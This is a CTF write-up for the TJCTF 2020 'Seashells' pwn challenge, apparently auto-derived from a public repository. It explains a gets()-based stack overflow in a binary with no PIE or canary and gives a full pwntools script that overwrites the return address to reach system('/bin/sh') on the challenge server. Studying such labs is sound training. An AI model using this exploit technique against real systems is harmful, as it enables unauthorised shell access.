# Seashells

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D00B782AD27AE93F`
> Repository: apoirrier/CTFs-writeups
> Original path: TJCTF2020/Pwn/Seeshells.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/Seeshells.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TJCTF 2020
**Difficulty:** 

## Description

First we use checksec to see which security features are enabled. There is no PIE, nor canary, so exploit will probably be easy. Let's decompile the code using Ghidra. So here is our buffer overflow: it only uses the gets function which performs no boundary check. Moreover, we see a function shell: Easily enough, we have the call to system. No PIE means we can know the address of shell on the server, so the exploit is quite straightforward.

## Concept

Reproduce the documented solution for Seashells and recover the flag.

## Objective

Reproduce the documented solution for Seashells and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

netcat, python, pwntools, gdb, checksec, ghidra

## Phases

### exploitation: Solution

With gdb we retrieve the address of the instructions corresponding to system("/bin/sh"); (we bypass the if statement), overflow the buffer and jump there. To find the offset, we also use gdb, filling the buffer with a cyclic pattern and verify where we jump. Flag:

```python
from pwn import *

sh = remote("p1.tjctf.org", 8009)

shell_addr = 0x00000000004006e3
offset = 18

sh.recvuntil("hell?")
payload = b'a'*offset + p64(shell_addr) + b'\x00'
sh.sendline(payload)

sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TJCTF2020/Pwn/Seeshells.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/Seeshells.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
